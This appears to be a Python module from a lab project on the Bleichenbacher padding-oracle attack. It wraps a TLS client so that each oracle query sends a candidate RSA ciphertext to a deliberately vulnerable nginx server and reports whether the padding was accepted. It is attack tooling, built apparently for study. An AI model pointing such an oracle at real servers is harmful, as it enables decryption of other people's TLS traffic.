"""Oracle wrapper bridging the Bleichenbacher algorithm to the live server.

`bleichenbacher.attack` expects a callable `oracle(c) -> bool` taking the
candidate ciphertext as an integer. This module turns that into a
sequence of TLS handshakes against the lab nginx instance, where each
handshake sends the candidate ciphertext as the ClientKeyExchange and
classifies the server's alert response.
"""

from __future__ import annotations

from . import pkcs1, tls_client


class TLSOracle:
    """Padding oracle backed by the lab's vulnerable nginx server."""

    def __init__(self, host: str, port: int, modulus_byte_length: int):
        self._host = host
        self._port = port
        self._k = modulus_byte_length
        self.queries = 0

    def __call__(self, c: int) -> bool:
        self.queries += 1
        ciphertext = pkcs1.i2osp(c, self._k)
        response = tls_client.query_oracle(self._host, self._port, ciphertext)
        return response.padding_was_valid
